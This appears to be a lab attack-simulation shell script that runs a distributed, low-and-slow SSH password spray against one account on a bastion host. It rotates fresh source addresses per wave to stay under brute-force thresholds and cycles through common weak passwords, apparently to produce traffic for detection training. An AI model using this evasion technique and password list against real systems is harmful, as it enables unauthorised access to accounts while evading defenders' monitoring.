#!/bin/sh
# A botnet: many addresses each try only a few passwords on ONE account (T1110, low-and-slow). R9.
# Each wave comes from a fresh batch of addresses, so no single IP crosses the brute-force threshold.
STEP_TOTAL=4; . /lab/attacks/lib.sh
target=$(pick 1 deploy admin root)
total=$(by_level 6 12 20)
per_wave=$(( (total + 3) / 4 ))

wave() {
    say "wave from $1 addresses"
    k=0
    while [ "$k" -lt "$1" ]; do
        use_ip
        t=$(rand 2 3); j=0
        while [ "$j" -lt "$t" ]; do
            pw=$(pick 1 123456 password Welcome1 Summer2026 Winter2026 Passw0rd! changeme letmein qwerty)
            ssh_try bastion "$target" "$pw"
            j=$((j + 1)); nap
        done
        drop_ips
        k=$((k + 1))
    done
}

step "First wave of the botnet against '$target' on the bastion"
wave "$per_wave"
step "Second wave from a fresh set of addresses"
wave "$per_wave"
step "Third wave, still a few guesses per address"
wave "$per_wave"
step "Final wave to finish the password list"
wave "$per_wave"
say "password spray finished against '$target' from ~$total addresses"
done_attack "spray finished"
